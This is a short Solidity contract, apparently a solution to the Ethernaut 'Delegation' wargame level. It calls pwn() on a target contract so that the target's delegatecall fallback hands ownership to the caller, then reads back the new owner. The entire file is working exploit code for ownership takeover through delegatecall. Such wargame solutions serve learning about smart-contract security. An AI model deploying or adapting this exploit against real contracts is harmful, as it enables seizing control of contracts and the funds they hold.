// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IDelegation {
    function owner() external view returns (address);
}

contract DelegationHack {
    IDelegation public delegate;
    address public delegation;

    constructor(address _delegateAddress) {
        delegate = IDelegation(_delegateAddress);
        delegation = _delegateAddress;
    }

    function hack() public {
        (bool success, ) = delegation.call(abi.encodeWithSignature("pwn()"));
        require(success, "pwn failed");
    }

    function newOwner() public view returns (address) {
        return delegate.owner();
    }
}
